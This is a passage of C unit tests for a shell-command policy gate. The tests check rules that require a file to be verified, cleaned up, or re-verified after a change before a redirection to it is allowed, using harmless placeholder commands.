      "verify_path scratch && { : >scratch >./scratch; clear_token scratch; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY_ESCALATE, 4841);
  check_with_limits(gate, "verify_path scratch && : &>scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  check_with_limits(gate, ": &>scratch; clear_token scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4842);
  CHECK(sg_gate_set_effect_rules(gate, &inferred, 1) == SG_OK);
  st_policy_free(verify);

  char owned_path[] = "/project/scratch";
  char repeated_path[] = "/project/scratch";
  sg_effect_rule_t copied[] = {inferred, rule};
  copied[0].id = 4843;
  copied[0].first.path = owned_path;
  copied[1].first.path = owned_path;
  copied[1].second.path = repeated_path;
  copied[1].outcome = SG_VERDICT_DENY_ESCALATE;
  CHECK(sg_gate_set_effect_rules(gate, copied, 2) == SG_OK);
  owned_path[1] = 'x';
  repeated_path[1] = 'y';
  check_with_limits(gate, ": >scratch; clear_token scratch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >scratch", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY_ESCALATE, 4821);
  CHECK(sg_gate_set_effect_rules(gate, &inferred, 1) == SG_OK);

  CHECK(shell_dep_graph_parse(stale, sizeof stale - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                 &unproved_capture) == SG_OK);
  CHECK(unproved_capture.status == SG_EFFECT_UNKNOWN &&
        unproved_capture.rule_id == 4821 &&
        unproved_capture.first_edge == UINT32_MAX);
  check_with_limits(gate, "emit row >scratch & clear_token scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  check_with_limits(gate, "emit row >other & clear_token scratch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  /* Fixed-path and scoped open proofs use the same return-phase selector. */
  sg_effect_rule_t strict = {
      .id = 4825,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN,
                .path = "/project/scratch",
                .path_length = sizeof("/project/scratch") - 1},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = clean,
                 .operand_model = &cleanup},
      .join = SG_EFFECT_JOIN_FILE,
      .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
      .cleanup_requires_success = true,
  };
  sg_effect_rule_t modes[] = {strict, strict};
  modes[0].id = strict.id - 1;
  modes[0].cleanup_requires_success = false;
  CHECK(sg_gate_set_effect_rules(gate, modes, 2) == SG_OK);
  check_with_limits(gate, ": >scratch; clear_token scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4825);
  st_policy_t *always_clean = command_policy("true *");
  const sg_effect_operand_model_t clean_success = {
      .shape_policy = always_clean,
      .command = OPERAND_TEXT("true"),
      .argument = 1,
  };
  strict.second.owner_policy = always_clean;
  strict.second.operand_model = &clean_success;
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  check_with_limits(gate, ": >scratch; ! true scratch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  strict.first.path = NULL;
  strict.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  check_with_limits(gate, ": >scratch >second; true scratch; true second",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    ": >scratch >second; true scratch; true second <input",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4825);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(always_clean);
  rule.cleanup_exits = SG_EFFECT_CLEANUP_EXIT_SUCCESS;
  rule.first.path = "/project/scratch";
  rule.first.path_length = sizeof("/project/scratch") - 1u;
  rule.second = (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                                     .owner_policy = clean,
                                     .operand_model = &cleanup};
  rule.action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT;
  rule.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >scratch; false", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, ": >scratch; true", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, rule.id);
  check_with_limits(gate, ": >scratch; clear_token scratch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(clean);
  st_policy_free(commands);
}

static void test_scoped_open_verification(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("verify_token *");
  add_command_pattern(commands, "verify_token --strict *");
  add_command_pattern(commands, "emit *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *verify = command_policy("verify_token *");
  const sg_effect_operand_model_t verifier = {.shape_policy = verify,
                                              .command =
                                                  OPERAND_TEXT("verify_token"),
                                              .argument = 1};
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {
      .id = 4827,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = verify,
                 .operand_model = &verifier},
      .join = SG_EFFECT_JOIN_FILE,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "verify_token a && verify_token b && : >a >b",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check_with_limits(gate, "verify_token a && : >a >b", &limits,
                        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4827);
  CHECK(hit.first_edge < graph.edge_count);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  const shell_dep_doc_t *offending =
      &graph.nodes[graph.edges[hit.first_edge].to].doc;
  CHECK(offending->path_len == 1u && offending->path[0] == 'b');
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4827);

  const char *aliases_covered[] = {
      "verify_token /project/a && : >a >./a",
      "verify_token /elsewhere/a && : >/elsewhere/a"};
  for (size_t j = 0; j < sizeof aliases_covered / sizeof *aliases_covered; ++j)
    check_with_limits(gate, aliases_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *aliases_unproved[] = {"verify_token /elsewhere/a && : >a",
                                    "verify_token aa && : >a"};
  for (size_t j = 0; j < sizeof aliases_unproved / sizeof *aliases_unproved;
       ++j)
    check_with_limits(gate, aliases_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4827);

  const char *raw_covered[] = {"! verify_token a || : >a",
                               "verify_token a || verify_token a && : >a"};
  for (size_t j = 0; j < sizeof raw_covered / sizeof *raw_covered; ++j)
    check_with_limits(gate, raw_covered[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *raw_unproved[] = {"! verify_token a && : >a",
                                "verify_token a; : >a",
                                "verify_token a || : >a"};
  for (size_t j = 0; j < sizeof raw_unproved / sizeof *raw_unproved; ++j)
    check_with_limits(gate, raw_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4827);

  const char *routes_covered[] = {
      "if probe; then verify_token a && : >a; else verify_token b && : >b; fi",
      "if probe; then verify_token a; else verify_token ./a; fi && : >a"};
  for (size_t j = 0; j < sizeof routes_covered / sizeof *routes_covered; ++j)
    check_with_limits(gate, routes_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *routes_unproved[] = {
      "if probe; then verify_token a; else verify_token b; fi && : >a",
      "if probe; then verify_token a && : >b; else verify_token b && : >a; fi"};
  for (size_t j = 0; j < sizeof routes_unproved / sizeof *routes_unproved; ++j)
    check_with_limits(gate, routes_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4827);

  const char *own_setup_covered[] = {"verify_token a && verify_token a >a",
                                     "verify_token a && { probe; } >a"};
  for (size_t j = 0; j < sizeof own_setup_covered / sizeof *own_setup_covered;
       ++j)
    check_with_limits(gate, own_setup_covered[j], &limits, SG_EFFECT_NO_MATCH,
                      0, 0);

  const char *own_setup_unproved[] = {"verify_token a >a",
                                      "{ verify_token a; } >a",
                                      "if verify_token a; then :; fi >a"};
  for (size_t j = 0; j < sizeof own_setup_unproved / sizeof *own_setup_unproved;
       ++j)
    check_with_limits(gate, own_setup_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4827);

  const char *fail_covered[] = {"verify_token a <config && : >a",
                                "verify_token a && : >a <config"};
  for (size_t j = 0; j < sizeof fail_covered / sizeof *fail_covered; ++j)
    check_with_limits(gate, fail_covered[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *fail_unproved[] = {"verify_token a <config || : >a",
                                 "verify_token a <config; : >a"};
  for (size_t j = 0; j < sizeof fail_unproved / sizeof *fail_unproved; ++j)
    check_with_limits(gate, fail_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4827);

  const char *journal_covered[] = {
      "verify_token a && verify_token b && : >a >b 1>&-",
      "verify_token a && : &>a"};
  for (size_t j = 0; j < sizeof journal_covered / sizeof *journal_covered; ++j)
    check_with_limits(gate, journal_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *journal_unproved[] = {"verify_token b && : >a >b", ": >a 1>&-"};
  for (size_t j = 0; j < sizeof journal_unproved / sizeof *journal_unproved;
       ++j)
    check_with_limits(gate, journal_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4827);

  sg_effect_rule_t tree = rule;
  tree.first.path = "/project/tmp";
  tree.first.path_length = sizeof("/project/tmp") - 1u;
  tree.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &tree, 1) == SG_OK);
  check_with_limits(gate, "verify_token tmp/a && : >tmp/a >tmp2/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_token tmp/a && : >tmp/a >tmp/b", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4827);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t outside = tree;
  outside.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &outside, 1) == SG_OK);
  check_with_limits(gate, "verify_token tmp2/a && : >tmp/a >tmp2/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_token tmp/a && : >tmp/a >tmp2/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4827);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *private_emit = command_policy("emit private");
  sg_effect_rule_t selected = rule;
  selected.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  selected.first.owner_policy = private_emit;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(gate, "emit public >a; emit private >>b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_token a && emit private >a >>b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_token a && emit private >a &>b", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4827);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(private_emit);

  const char *unknown_covered[] = {"false && : >a >b", "exit 0; : >a >b"};
  for (size_t j = 0; j < sizeof unknown_covered / sizeof *unknown_covered; ++j)
    check_with_limits(gate, unknown_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *unknown_unproved[] = {"verify_token \"$target\" && : >a",
                                    "verify_token a && : >\"$target\"",
                                    "verify_token a && : >a &"};
  for (size_t j = 0; j < sizeof unknown_unproved / sizeof *unknown_unproved;
       ++j)
    check_with_limits(gate, unknown_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4827);

  const char uncaptured[] = "verify_token a && : >a";
  CHECK(shell_dep_graph_parse(uncaptured, sizeof uncaptured - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t missing;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &missing) ==
        SG_OK);
  CHECK(missing.status == SG_EFFECT_UNKNOWN && missing.rule_id == 4827 &&
        missing.first_edge == UINT32_MAX);
  check_with_limits(gate, uncaptured, &limits, SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_result_t uncrossed = check_with_limits(
      gate,
      "if probe; then verify_token a; else verify_token b && verify_token a; "
      "fi && : >a >b",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4827);
  const shell_dep_doc_t *bypass =
      &graph.nodes[graph.edges[uncrossed.first_edge].to].doc;
  CHECK(bypass->path_len == 1u && bypass->path[0] == 'b');

  sg_effect_rule_t invalid = tree;
  invalid.second.path = "/project/tmp/a";
  invalid.second.path_length = sizeof("/project/tmp/a") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.operand_model = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, ": >a", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                    4827);

  sg_effect_rule_t mixed[] = {rule, rule};
  mixed[1].id = 4828;
  mixed[1].action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT;
  CHECK(sg_gate_set_effect_rules(gate, mixed, 2) == SG_OK);
  check_with_limits(gate,
                    "verify_token a && : >a >b; verify_token a; verify_token b",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4827);
  check_with_limits(
      gate, "verify_token a && verify_token b && : >a >b; verify_token a",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4828);
  check_with_limits(gate,
                    "verify_token a && verify_token b && : >a >b; verify_token "
                    "a; verify_token b",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *strict = command_policy("verify_token --strict *");
  sg_effect_operand_model_t strict_model = verifier;
  strict_model.shape_policy = strict;
  strict_model.argument = 2;
  sg_effect_rule_t paired[] = {rule, rule};
  paired[0].id = 4820;
  paired[1].second.owner_policy = strict;
  paired[1].second.operand_model = &strict_model;
  CHECK(sg_gate_set_effect_rules(gate, paired, 2) == SG_OK);
  check_with_limits(gate, "verify_token a && : >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4827);
  check_with_limits(gate, "verify_token --strict a && : >a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(strict);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = tree;
    large[j].id = 10000u + j;
  }
  large[RULES - 1u] = rule;
  large[RULES - 1u].id = 14999;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(
      gate,
      "verify_token tmp/a && verify_token tmp/b && : >tmp/a >tmp/b >other",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  check_with_limits(
      gate, "verify_token tmp/a && verify_token tmp/b && : >tmp/a >tmp/b",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_gate_free(gate);
  st_policy_free(verify);
  st_policy_free(commands);
}

static void test_scoped_open_invalidation(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("verify_path *");
  add_command_pattern(commands, "change_path *");
  add_command_pattern(commands, "change_path * *");
  add_command_pattern(commands, "other_change *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true *");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "false *");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "emit *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);

  st_policy_t *verify = command_policy("verify_path *");
  st_policy_t *change = command_policy("change_path *");
  add_command_pattern(change, "change_path * *");
  sg_effect_operand_model_t verifier = {.shape_policy = verify,
                                        .command = OPERAND_TEXT("verify_path"),
                                        .argument = 1};
  sg_effect_operand_model_t writer = {.shape_policy = change,
                                      .command = OPERAND_TEXT("change_path"),
                                      .argument = 1};
  sg_effect_clause_t invalidator = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                                    .owner_policy = change,
                                    .operand_model = &writer};
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {.id = 4829,
                           .outcome = SG_VERDICT_DENY,
                           .first = {.kind = SG_EFFECT_OUTPUT_OPEN},
                           .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                                      .owner_policy = verify,
                                      .operand_model = &verifier},
                           .join = SG_EFFECT_JOIN_FILE,
                           .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
                           .invalidator = &invalidator};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "verify_path a && { change_path a; : >a; }", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(gate, "verify_path a && { change_path b; : >a; }", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  check_with_limits(gate,
                    "verify_path /project/a && { change_path ./a; : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(gate,
                    "verify_path a && { change_path /elsewhere/a; : >a; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);

  check_with_limits(gate, "verify_path a && { change_path a || : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(gate, "verify_path a && { ! change_path a && : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);

  check_with_limits(
      gate, "verify_path a && { change_path a; verify_path ./a && : >a; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "verify_path a && { change_path a; verify_path b && : >a; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);

  check_with_limits(
      gate, "verify_path a && if probe; then change_path a; else : >a; fi",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "verify_path a && { if probe; then change_path a; fi; : >a; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);

  check_with_limits(gate, "verify_path a && { false && change_path a; : >a; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path a && { true && change_path a; : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);

  check_with_limits(
      gate,
      "verify_path a && verify_path b && { change_path \"$target\"; : >a >b; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(gate, "change_path \"$target\"; verify_path a && : >a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_result_t remaining =
      check_with_limits(gate,
                        "verify_path a && verify_path b && { change_path "
                        "\"$target\"; verify_path a && : >a >b; }",
                        &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  const shell_dep_doc_t *stale =
      &graph.nodes[graph.edges[remaining.first_edge].to].doc;
  CHECK(stale->path_len == 1u && stale->path[0] == 'b');
  check_with_limits(gate,
                    "verify_path a && verify_path b && { change_path "
                    "\"$target\"; verify_path a && verify_path b && : >a >b; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t overlap = rule;
  overlap.invalidator = &rule.second;
  CHECK(sg_gate_set_effect_rules(gate, &overlap, 1) == SG_OK);
  check_with_limits(gate, "verify_path a && verify_path a && : >a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path a && { verify_path a || : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *fixed = command_policy("true *");
  sg_effect_operand_model_t fixed_model = {
      .shape_policy = fixed, .command = OPERAND_TEXT("true"), .argument = 1};
  sg_effect_clause_t fixed_reset = invalidator;
  fixed_reset.owner_policy = fixed;
  fixed_reset.operand_model = &fixed_model;
  sg_effect_rule_t setup = rule;
  setup.invalidator = &fixed_reset;
  CHECK(sg_gate_set_effect_rules(gate, &setup, 1) == SG_OK);
  check_with_limits(gate, "verify_path a && { true a <config || : >a; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path a && { true a <config && : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(fixed);

  check_with_limits(gate, "verify_path a && change_path a >a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path a && change_path a >a && : >a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);

  sg_effect_result_t wrong = check_with_limits(
      gate,
      "verify_path a && verify_path b && { change_path ./b; : >a >b 1>&-; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  CHECK(graph.edges[wrong.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[wrong.first_edge].from == wrong.first_owner);
  const shell_dep_doc_t *bad =
      &graph.nodes[graph.edges[wrong.first_edge].to].doc;
  CHECK(bad->path_len == 1u && bad->path[0] == 'b');

  sg_effect_rule_t tree = rule;
  tree.first.path = "/project/tmp";
  tree.first.path_length = sizeof("/project/tmp") - 1u;
  tree.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &tree, 1) == SG_OK);
  check_with_limits(
      gate, "verify_path tmp/a && { change_path tmp2/a; : >tmp/a >tmp2/a; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "verify_path tmp/a && { change_path tmp/a; : >tmp/a >tmp2/a; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  tree.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &tree, 1) == SG_OK);
  check_with_limits(
      gate, "verify_path tmp2/a && { change_path tmp/a; : >tmp/a >tmp2/a; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "verify_path tmp2/a && { change_path tmp2/a; : >tmp/a >tmp2/a; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *emit = command_policy("emit receipt");
  sg_effect_rule_t nonappend = rule;
  nonappend.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  nonappend.first.owner_policy = emit;
  CHECK(sg_gate_set_effect_rules(gate, &nonappend, 1) == SG_OK);
  check_with_limits(gate,
                    "verify_path a && { change_path a; emit receipt >>a; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "verify_path a && { change_path a; emit scratch >a; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "verify_path a && { change_path a; emit receipt >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(emit);

  const char retained[] = "verify_path a && { change_path b; : >a; }";
  CHECK(shell_dep_graph_parse(retained, sizeof retained - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t omitted;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &omitted) ==
        SG_OK);
  CHECK(omitted.status == SG_EFFECT_UNKNOWN && omitted.rule_id == 4829 &&
        omitted.first_edge == UINT32_MAX);
  check_with_limits(gate, retained, &limits, SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t invalid = rule;
  sg_effect_clause_t fixed_path = invalidator;
  fixed_path.path = "/project/a";
  fixed_path.path_length = sizeof("/project/a") - 1u;
  invalid.invalidator = &fixed_path;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.path = "/project/a";
  invalid.second.path_length = sizeof("/project/a") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = 0;
  invalid.second =
      (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND, .owner_policy = verify};
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "verify_path a && { change_path a; : >a; }", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);

  sg_effect_operand_model_t right_model = writer;
  right_model.argument = 2;
  sg_effect_clause_t right = invalidator;
  right.operand_model = &right_model;
  sg_effect_rule_t mixed[] = {rule, rule, rule};
  mixed[0].id = 4830;
  mixed[0].invalidator = NULL;
  mixed[1].id = 4831;
  mixed[1].invalidator = &right;
  CHECK(sg_gate_set_effect_rules(gate, mixed, 3) == SG_OK);
  check_with_limits(gate, "verify_path a && { change_path a b; : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(gate, "verify_path a && { change_path b a; : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4831);
  check_with_limits(gate, "verify_path a && { change_path b c; : >a; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].outcome = SG_VERDICT_REVIEW;
  }
  large[RULES - 1u].outcome = SG_VERDICT_DENY;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(
      gate, "verify_path a && { change_path a; verify_path a && : >a; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path a && { change_path a; : >a; }", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_gate_free(gate);
  st_policy_free(change);
  st_policy_free(verify);
  st_policy_free(commands);
}

static void test_exact_open_verification(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("verify_path *");
  add_command_pattern(commands, "change_path *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "emit *");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *verify = command_policy("verify_path *");
  st_policy_t *change = command_policy("change_path *");
  const sg_effect_operand_model_t verifier = {.shape_policy = verify,
                                              .command =
                                                  OPERAND_TEXT("verify_path"),
                                              .argument = 1};
  const sg_effect_operand_model_t writer = {.shape_policy = change,
                                            .command =
                                                OPERAND_TEXT("change_path"),
                                            .argument = 1};
